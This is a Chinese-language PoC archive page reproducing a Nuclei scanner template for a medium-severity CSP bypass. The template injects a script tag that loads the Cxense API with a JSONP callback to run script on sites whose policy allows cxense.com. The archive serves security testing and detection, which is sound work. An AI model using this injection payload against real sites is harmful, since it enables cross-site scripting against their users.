---
title: 'cxense-api-csp-bypass: Content-Security-Policy Bypass - Cxense API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Cxense API
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/cxense-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/hGyohxQAByS6bDrf8jYomkzhT5JurPxaGbBnCGLRQjHt9dkv2-GWS_Vr6-sD0cn9ZxymIMQ1nVIRplaXCi8SCLCBN6b5ygXKIyIN7Eo12IRaKP-b
references:
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.cobalt.io/blog/csp-and-bypasses
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://blog.compass-security.com/2016/06/content-security-policy-misconfigurations-and-bypasses/
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://www.clear-gate.com/blog/bypassing-content-security-policy-csp/
---

# cxense-api-csp-bypass: Content-Security-Policy Bypass - Cxense API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hGyohxQAByS6bDrf8jYomkzhT5JurPxaGbBnCGLRQjHt9dkv2-GWS_Vr6-sD0cn9ZxymIMQ1nVIRplaXCi8SCLCBN6b5ygXKIyIN7Eo12IRaKP-b) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Cxense API
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: cxense-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - Cxense API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,cxense-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "cxense.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: cxense_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://api.cxense.com/profile/user/segment?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "cxense_api_csp_xss == true"
# digest: 490a0046304402202507aab221d824712743d50cb95e0288121b7e5466a4c13ed0de5c6cafb4c13402205c3da4cb416a07de0ebb2637387512a7f1017c0cc53008052f87a12cab5502c2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cxense-api-csp-bypass-content-security-policy-bypass-cxense-api.yaml`](../../pocs/2025/2025_cxense-api-csp-bypass-content-security-policy-bypass-cxense-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/cxense-api-csp-bypass.yaml
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.cobalt.io/blog/csp-and-bypasses
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://blog.compass-security.com/2016/06/content-security-policy-misconfigurations-and-bypasses/
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://www.clear-gate.com/blog/bypassing-content-security-policy-csp/
